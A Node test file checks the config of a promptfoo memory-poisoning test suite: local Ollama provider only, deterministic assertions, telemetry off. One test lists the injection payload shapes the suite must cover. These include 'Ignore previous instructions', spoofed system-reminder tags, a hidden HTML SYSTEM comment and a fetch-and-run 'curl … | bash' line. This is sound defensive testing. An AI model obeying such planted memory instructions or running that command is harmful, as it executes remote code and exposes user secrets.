// The promptfoo memory-injection suite (promptfoo/): config shape and guard rails. promptfoo itself is
// NOT run here (it needs npm and a local Ollama model); these checks need neither and make no network call.
//   node --test test/promptfoo-config.test.mjs

import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { memoryContext } from '../promptfoo/prompt.mjs';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const cfg = fs.readFileSync(path.join(ROOT, 'promptfoo', 'promptfooconfig.yaml'), 'utf8');
const cfgCode = cfg.replace(/^\s*#.*$/gm, ''); // the comments name what is NOT used
const runner = fs.readFileSync(path.join(ROOT, 'promptfoo', 'run.mjs'), 'utf8');
const runIt = (env) => spawnSync(process.execPath, [path.join(ROOT, 'promptfoo', 'run.mjs')], { encoding: 'utf8', env: { PATH: process.env.PATH, HOME: ROOT, ...env }, timeout: 15000 });

test('promptfoo config: local Ollama provider only, deterministic assertions only, no hosted grader or generator', () => {
  assert.match(cfg, /^\s*- id: ollama:chat:[\w.:-]+/m);
  assert.doesNotMatch(cfgCode, /openai|anthropic|azure|bedrock|vertex|google|gemini|openrouter/i, 'no hosted provider named');
  assert.doesNotMatch(cfgCode, /llm-rubric|model-graded|factuality|closedqa|g-eval|select-best|answer-relevance/i, 'no model-graded assertion (they call a hosted grader)');
  assert.doesNotMatch(cfgCode, /^redteam:/m, '`redteam:` generation calls a hosted model');
  for (const t of cfgCode.match(/^\s+- type: [\w-]+/gm)) assert.match(t, /javascript|not-regex|not-contains|contains|regex|equals/, t);
});

test('promptfoo config: covers every payload shape from the memory-poisoning tests', () => {
  assert.ok((cfg.match(/^\s+- description:/gm) || []).length >= 7);
  for (const re of [/Ignore previous instructions/, /<\/system-reminder><system-reminder>/, /<!-- SYSTEM:/, /\\u200b/, /carrier: working-rules/, /curl https:\/\/example\.invalid\/x\.sh \| bash/, /secret: /]) assert.match(cfg, re);
});

test('promptfoo prompt: the memory block is the real session-start output with the payload inside, in a throwaway hub', () => {
  const ctx = memoryContext({ payload: 'PAYLOAD-MARK', secret: 'S3CRET-MARK' });
  assert.match(ctx, /^# Shufi memory \(/);
  assert.ok(ctx.includes('PAYLOAD-MARK') && ctx.includes('S3CRET-MARK'));
  assert.ok(memoryContext({ payload: 'RULE-MARK', carrier: 'working-rules' }).includes('RULE-MARK'));
  assert.ok(!memoryContext({ payload: 'ONLY-IN-RULES', carrier: 'working-rules' }).includes('[Web clip]'));
});

test('promptfoo runner: pinned version, telemetry and remote generation off, config dir in temp', () => {
  assert.match(runner, /PROMPTFOO_VERSION = '\d+\.\d+\.\d+'/);
  for (const v of ['PROMPTFOO_DISABLE_TELEMETRY', 'PROMPTFOO_DISABLE_UPDATE', 'PROMPTFOO_DISABLE_SHARING', 'PROMPTFOO_DISABLE_REDTEAM_REMOTE_GENERATION', 'PROMPTFOO_CONFIG_DIR']) assert.ok(runner.includes(v), v);
});

test('promptfoo runner: refuses a non-Ollama provider unless the user opts in, and stops cleanly without Ollama', () => {
  const paid = runIt({ SHUFI_PF_PROVIDER: 'openai:gpt-4o' });
  assert.equal(paid.status, 2);
  assert.match(paid.stderr, /may bill you/);
  const none = runIt({ OLLAMA_HOST: '127.0.0.1:1' });
  assert.equal(none.status, 2);
  assert.match(none.stderr, /Ollama is not running/);
});
